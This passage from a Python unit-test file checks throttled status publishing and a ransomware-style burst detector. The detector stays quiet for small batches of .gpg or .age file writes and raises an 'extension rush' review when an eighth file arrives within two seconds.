            # Unchanged idle status.json throttled to 10s, immediate on state change
            self.assertTrue(svc.publish_periodic(100.0, min_interval=10.0))
            self.assertFalse(svc.publish_periodic(102.0, min_interval=10.0))
            self.assertFalse(svc.publish_periodic(108.0, min_interval=10.0))
            self.assertTrue(svc.publish_periodic(110.0, min_interval=10.0))
            # State change writes immediately even 1s later
            svc.process_count = 7
            self.assertTrue(svc.publish_periodic(111.0, min_interval=10.0))
            self.assertEqual(save_spy.call_count, 3)

    def test_behavior_ctypes_restype_and_gpg_age_burst_detection(self) -> None:
        self.assertIs(behavior.libc.inotify_init1.restype, ctypes.c_int)
        self.assertIs(behavior.libc.inotify_add_watch.restype, ctypes.c_int)

        for ext in (".gpg", ".age"):
            reviews: list[tuple] = []
            changes = behavior.Changes(lambda lvl, path, reason: reviews.append((lvl, path, reason)))
            # Single-file or small-batch (7 files) user encryption MUST NOT alert
            for i in range(7):
                changes.record(Path(f"/home/u/Documents/doc{i}.pdf{ext}"), 10.0 + i * 0.05, behavior.CLOSE_WRITE)
            self.assertEqual(reviews, [], ext)
            # 8th distinct document within 2s fires EXTENSION_RUSH review
            changes.record(Path(f"/home/u/Documents/doc7.pdf{ext}"), 10.4, behavior.CLOSE_WRITE)
            self.assertEqual(len(reviews), 1, ext)
            self.assertEqual(reviews[0][2], inspection.EXTENSION_RUSH)


if __name__ == "__main__":
    unittest.main()
